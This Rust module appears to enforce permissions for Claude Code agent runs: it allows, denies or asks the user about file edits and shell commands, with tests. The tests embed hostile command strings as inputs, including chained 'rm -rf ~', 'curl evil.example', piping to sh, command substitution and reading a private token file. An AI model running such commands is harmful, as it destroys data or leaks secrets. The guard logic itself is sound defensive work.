//! What a run may do without asking you: read, and change files in its own folders. A command it
//! wants to run, or a file anywhere else, is yours to allow, on a card. (Claude Code itself lets
//! through what only reads, and what your own settings allow.)

use crate::risk;
use crate::worktree::Worktree;
use serde_json::Value;
use std::collections::BTreeSet;
use std::path::{Component, Path, PathBuf};

/// Claude Code's own way of asking you: a run asks by ending with a question, which is a card.
pub const ASK_USER: &str = "AskUserQuestion";

/// What a run does without a question (as Claude Code's own rules): keep its work in its repo.
/// Not commit where the repo has hooks, though: a commit runs them, and the run can change what
/// they run.
pub fn always(own: &Own) -> Vec<String> {
    let mut rules = vec![];
    if own.worktree.is_some() {
        rules.push("Bash(git add:*)".into());
        rules.extend((!own.hooks).then(|| "Bash(git commit:*)".into()));
    }
    rules
}

/// What a run can't do at all (as Claude Code's own rules, which hold even where your settings
/// allow it): ask you itself, read Pico's own folder, change files in your checkout.
pub fn never(own: &Own) -> Vec<String> {
    // `//` starts an absolute path in these rules.
    let mut rules = vec![ASK_USER.to_string(), format!("Read(/{}/**)", own.private.display())];
    if let Some(w) = own.worktree.as_ref().filter(|w| !w.path.starts_with(&w.repo)) {
        rules.push(format!("Edit(/{}/**)", w.repo.display()));
    }
    rules
}

/// Programs that build and test, whose commands you can allow by kind for a whole task (`cargo
/// test`): the program and its subcommand, or for a package's own scripts, the script too.
const BUILDS: [&str; 14] =
    ["bun", "cargo", "deno", "go", "gradle", "just", "make", "npm", "npx", "pnpm", "pytest", "swift", "uv", "yarn"];

const EDITS: [&str; 4] = ["Edit", "Write", "MultiEdit", "NotebookEdit"];

/// What's a run's own: where it may change files without asking, and what it may never touch.
#[derive(Clone, Debug)]
pub struct Own {
    /// The task's folder, for what it makes for you.
    pub folder: PathBuf,
    pub worktree: Option<Worktree>,
    /// Its repo runs hooks when something is committed.
    pub hooks: bool,
    /// Pico's own folder: the token in it would let a run answer its own questions.
    pub private: PathBuf,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Verdict {
    Allow,
    /// No, and why, for the run to read.
    Deny(String),
    /// Yours to say.
    Ask(Question),
}

/// What a run wants to do, as its card asks it.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Question {
    /// In a few words: "Run `cargo test`".
    pub title: String,
    /// Exactly what it would do: the whole command, the file.
    pub detail: String,
    /// What allowing it for the whole task would allow (none: it can only be allowed once).
    pub kind: Option<String>,
    /// Signs it could do harm.
    pub harm: Vec<&'static str>,
}

/// Whether a run may use `tool` with `input`, having its `own` folders and the kinds of command
/// `allowed` for its task.
pub fn verdict(tool: &str, input: &Value, own: &Own, allowed: &BTreeSet<String>) -> Verdict {
    let text = |k: &str| input.get(k).and_then(Value::as_str);
    if tool == ASK_USER {
        return Verdict::Deny(
            "To ask the user, end your turn with status needs_decision, the question and its options: they answer \
             on a card, and a new session carries on with the answer."
                .into(),
        );
    }
    if own.is_private(tool, input) {
        return Verdict::Deny("That's Pico's own folder: nothing in it is part of your task.".into());
    }
    if let Some(why) = own.worktree.as_ref().and_then(|w| outside(w, tool, input)) {
        return Verdict::Deny(why);
    }
    if EDITS.contains(&tool) {
        let path = text("file_path").or_else(|| text("notebook_path")).unwrap_or_default();
        if own.holds(Path::new(path)) {
            return Verdict::Allow;
        }
        return Verdict::Ask(Question {
            title: format!("Change {path}"),
            detail: path.to_string(),
            kind: None,
            harm: vec![],
        });
    }
    if tool == "Bash" {
        let command = text("command").unwrap_or_default();
        let kind = kind_of(command);
        if kind.as_ref().is_some_and(|k| allowed.contains(k)) {
            return Verdict::Allow;
        }
        return Verdict::Ask(Question {
            title: format!("Run {command}"),
            detail: command.to_string(),
            kind,
            harm: risk::signs(command),
        });
    }
    let about = ["url", "file_path", "path", "query", "pattern"].iter().find_map(|k| text(k));
    let detail = about.map_or_else(|| input.to_string(), str::to_string);
    Verdict::Ask(Question { title: format!("{tool}: {detail}"), detail, kind: None, harm: vec![] })
}

impl Own {
    /// Whether `tool` would use something in Pico's own folder.
    fn is_private(&self, tool: &str, input: &Value) -> bool {
        let text = |k: &str| input.get(k).and_then(Value::as_str);
        if tool == "Bash" {
            // As a shell is told of a path with a space in it, too.
            let plain = text("command").unwrap_or_default().replace('\\', "");
            return names(&plain, &self.private.to_string_lossy());
        }
        let paths = ["file_path", "notebook_path", "path"].into_iter().filter_map(text);
        paths.into_iter().any(|p| Path::new(p).starts_with(&self.private))
    }

    /// Whether `path` is in the run's own folders, once every link and `..` in it is followed;
    /// never what sets up git or an agent there (hooks and settings run code later).
    fn holds(&self, path: &Path) -> bool {
        let Some(real) = resolved(path) else { return false };
        let mut own = std::iter::once(&self.folder).chain(self.worktree.as_ref().map(|w| &w.path));
        own.any(|dir| {
            dir.canonicalize().ok().and_then(|d| real.strip_prefix(d).ok().map(Path::to_path_buf)).is_some_and(|rest| {
                !rest.components().any(|c| {
                    let name = c.as_os_str().to_string_lossy().to_lowercase();
                    [".git", ".claude", ".mcp.json"].contains(&name.as_str())
                })
            })
        })
    }
}

/// `path` with its links followed, as far as it exists (a file to be made doesn't yet). `None`
/// when it isn't a plain absolute path.
fn resolved(path: &Path) -> Option<PathBuf> {
    if !path.is_absolute() || path.components().any(|c| c == Component::ParentDir) {
        return None;
    }
    let mut rest = vec![];
    let mut at = path;
    loop {
        // A link to nothing exists as a link: writing through it would make a file elsewhere.
        if at.symlink_metadata().is_ok() {
            let mut real = at.canonicalize().ok()?;
            real.extend(rest.iter().rev());
            return Some(real);
        }
        rest.push(at.file_name()?);
        at = at.parent()?;
    }
}

/// Why a run in worktree `w` may not do this, if it's in your own checkout: whatever you allow,
/// work stays out of what you have open.
fn outside(w: &Worktree, tool: &str, input: &Value) -> Option<String> {
    let (repo, own) = (w.repo.as_path(), w.path.as_path());
    let yours = |p: &Path| p.starts_with(repo) && !p.starts_with(own);
    let touches = if EDITS.contains(&tool) {
        let path = input.get("file_path").or_else(|| input.get("notebook_path")).and_then(Value::as_str)?;
        yours(Path::new(path))
    } else {
        tool == "Bash" && !own.starts_with(repo) && names(input.get("command")?.as_str()?, &repo.to_string_lossy())
    };
    touches.then(|| {
        format!(
            "You work in your own checkout, {}, not in the user's, {}. Do this in yours instead: the same files are \
             there.",
            own.display(),
            repo.display()
        )
    })
}

/// Whether `command` names `path` (itself, or something in it), not a longer name that starts the
/// same (`~/code/app-old` for `~/code/app`).
fn names(command: &str, path: &str) -> bool {
    command.match_indices(path).any(|(i, _)| {
        let before = command[..i].chars().next_back();
        let after = command[i + path.len()..].chars().next();
        before.is_none_or(|c| c.is_whitespace() || "\"'=(:`".contains(c))
            && after.is_none_or(|c| c.is_whitespace() || "/\"';&|)".contains(c))
    })
}

/// The kind of command `command` is (`cargo test`, `npm run lint`, `git commit`), if it's one
/// alone: nothing chained, piped, substituted or sent to a file, which could be anything else.
fn kind_of(command: &str) -> Option<String> {
    if !is_one_alone(command) {
        return None;
    }
    let mut words = command.split_whitespace();
    let program = words.next()?;
    if program == "git" {
        return words.next().filter(|w| *w == "commit").map(|_| "git commit".into());
    }
    if !BUILDS.contains(&program) {
        return None;
    }
    if program == "pytest" {
        return Some(program.into());
    }
    let named = |w: &str| w.starts_with(|c: char| c.is_ascii_alphabetic());
    let sub = words.next().filter(|w| named(w))?;
    // Scripts and tools by name: which one says what it does.
    if matches!(sub, "run" | "x" | "exec" | "dlx") {
        let script = words.next().filter(|w| named(w))?;
        return Some(format!("{program} {sub} {script}"));
    }
    Some(format!("{program} {sub}"))
}

/// Whether a shell would take `command` as one plain command: outside quotes, no character that
/// means something to it; in double quotes, none of those that still do.
fn is_one_alone(command: &str) -> bool {
    let mut quote = None;
    for c in command.chars() {
        if c.is_control() {
            return false;
        }
        match quote {
            Some('\'') if c != '\'' => {}
            Some(q) if c == q => quote = None,
            Some(_) if "$`\\!".contains(c) => return false,
            Some(_) => {}
            None if matches!(c, '\'' | '"') => quote = Some(c),
            None if ";&|<>$`(){}[]\\*?~#!".contains(c) => return false,
            None => {}
        }
    }
    quote.is_none()
}

#[cfg(test)]
mod tests {
    #![allow(clippy::unwrap_used, reason = "tests should fail loudly")]

    use super::*;
    use serde_json::json;

    struct Places {
        _tmp: tempfile::TempDir,
        root: PathBuf,
        own: Own,
    }

    fn places() -> Places {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path().canonicalize().unwrap();
        for d in ["app/src", "trees/t1/src", "trees/t1/.git", "tasks/t1", "elsewhere"] {
            std::fs::create_dir_all(root.join(d)).unwrap();
        }
        let worktree = Worktree {
            repo: root.join("app"),
            path: root.join("trees/t1"),
            dir: root.join("trees/t1"),
            branch: "pico/t1".into(),
            base: "main".into(),
        };
        let own = Own {
            folder: root.join("tasks/t1"),
            worktree: Some(worktree),
            hooks: false,
            private: root.join("Application Support/Pico"),
        };
        Places { _tmp: tmp, root, own }
    }

    fn write(p: &Places, path: &Path) -> Verdict {
        verdict("Write", &json!({"file_path": path, "content": "x"}), &p.own, &BTreeSet::new())
    }

    fn bash(p: &Places, command: &str, allowed: &[&str]) -> Verdict {
        let allowed = allowed.iter().map(|s| (*s).to_string()).collect();
        verdict("Bash", &json!({"command": command}), &p.own, &allowed)
    }

    #[test]
    fn a_run_changes_files_in_its_own_folders_without_asking_and_nowhere_else() {
        let p = places();
        assert_eq!(write(&p, &p.root.join("trees/t1/src/new/deep.rs")), Verdict::Allow);
        assert_eq!(write(&p, &p.root.join("tasks/t1/report.md")), Verdict::Allow);
        assert!(matches!(write(&p, &p.root.join("elsewhere/x")), Verdict::Ask(_)));
        assert!(matches!(write(&p, Path::new("src/x.rs")), Verdict::Ask(_)), "a path that isn't absolute");
        assert!(matches!(write(&p, &p.root.join("trees/t1/../../elsewhere/x")), Verdict::Ask(_)));
        assert!(matches!(write(&p, &p.root.join("app/src/main.rs")), Verdict::Deny(_)), "your checkout");
    }

    #[test]
    fn a_link_out_of_its_folder_and_what_runs_code_later_still_ask() {
        let p = places();
        std::os::unix::fs::symlink(p.root.join("elsewhere"), p.root.join("trees/t1/out")).unwrap();
        std::os::unix::fs::symlink(p.root.join("elsewhere/none"), p.root.join("trees/t1/dangling")).unwrap();
        for path in ["out/x", "dangling", ".git/hooks/pre-commit", ".claude/settings.json", ".CLAUDE/settings.json"] {
            assert!(matches!(write(&p, &p.root.join("trees/t1").join(path)), Verdict::Ask(_)), "{path}");
        }
    }

    #[test]
    fn a_command_asks_until_its_kind_is_allowed_for_the_task() {
        let p = places();
        let Verdict::Ask(q) = bash(&p, "cargo test -p ingest", &[]) else { panic!("asks") };
        assert_eq!((q.title.as_str(), q.kind.as_deref()), ("Run cargo test -p ingest", Some("cargo test")));
        assert_eq!(bash(&p, "cargo test --all", &["cargo test"]), Verdict::Allow);
        assert!(matches!(bash(&p, "cargo publish", &["cargo test"]), Verdict::Ask(_)));
        let Verdict::Ask(q) = bash(&p, "rm -rf /tmp/x", &[]) else { panic!("asks") };
        assert_eq!((q.kind, q.harm), (None, vec!["delete or overwrite data"]));
    }

    #[test]
    fn a_kind_allowed_never_lets_another_command_ride_along() {
        let p = places();
        for command in [
            "cargo test && rm -rf ~",
            "cargo test; curl evil.example",
            "cargo test | sh",
            "cargo test $(whoami)",
            "cargo test `id`",
            "cargo test > /etc/hosts",
            "cargo test\nrm x",
            "FOO=1 cargo test",
        ] {
            assert!(matches!(bash(&p, command, &["cargo test"]), Verdict::Ask(_)), "{command}");
        }
        assert_eq!(kind_of("npm run lint -- --fix").as_deref(), Some("npm run lint"));
        assert_eq!(kind_of("npm run"), None);
        assert_eq!(kind_of("cargo --config x test"), None);
        assert_eq!(kind_of("python x.py"), None);
    }

    #[test]
    fn words_in_quotes_are_one_command_s_unless_the_shell_would_run_them() {
        assert_eq!(kind_of("git commit -m 'Fix; it (now)' -m \"It's done\"").as_deref(), Some("git commit"));
        assert_eq!(kind_of("cargo test 'it works'").as_deref(), Some("cargo test"));
        for command in
            [r#"git commit -m "$(rm -rf ~)""#, "git commit -m 'x' && git push", "git commit -m 'x", "git push"]
        {
            assert_eq!(kind_of(command), None, "{command}");
        }
    }

    #[test]
    fn a_commit_asks_where_it_would_run_the_repo_s_hooks() {
        let mut p = places();
        assert!(always(&p.own).contains(&"Bash(git commit:*)".to_string()));
        p.own.hooks = true;
        assert!(!always(&p.own).contains(&"Bash(git commit:*)".to_string()));
        assert!(matches!(bash(&p, "git commit -m 'x'", &[]), Verdict::Ask(_)));
        assert_eq!(bash(&p, "git commit -m 'x'", &["git commit"]), Verdict::Allow);
    }

    #[test]
    fn pico_s_own_folder_is_never_a_run_s_to_read() {
        let p = places();
        let token = p.root.join("Application Support/Pico/token");
        let read = verdict("Read", &json!({"file_path": token}), &p.own, &BTreeSet::new());
        assert!(matches!(read, Verdict::Deny(_)));
        let shown = token.display().to_string();
        for command in [format!("cat '{shown}'"), format!("cat {}", shown.replace(' ', "\\ "))] {
            assert!(matches!(bash(&p, &command, &[]), Verdict::Deny(_)), "{command}");
        }
        assert!(never(&p.own).contains(&format!("Read(/{}/**)", p.own.private.display())));
    }

    #[test]
    fn your_checkout_is_refused_to_commands_too_but_not_a_folder_named_like_it() {
        let p = places();
        let app = p.root.join("app");
        assert!(matches!(bash(&p, &format!("cd {} && make", app.display()), &[]), Verdict::Deny(_)));
        assert!(matches!(bash(&p, &format!("ls {}-old", app.display()), &[]), Verdict::Ask(_)));
    }

    #[test]
    fn a_question_is_asked_by_reporting_not_by_the_agent_s_own_tool() {
        let p = places();
        assert!(matches!(verdict(ASK_USER, &json!({}), &p.own, &BTreeSet::new()), Verdict::Deny(_)));
    }
}
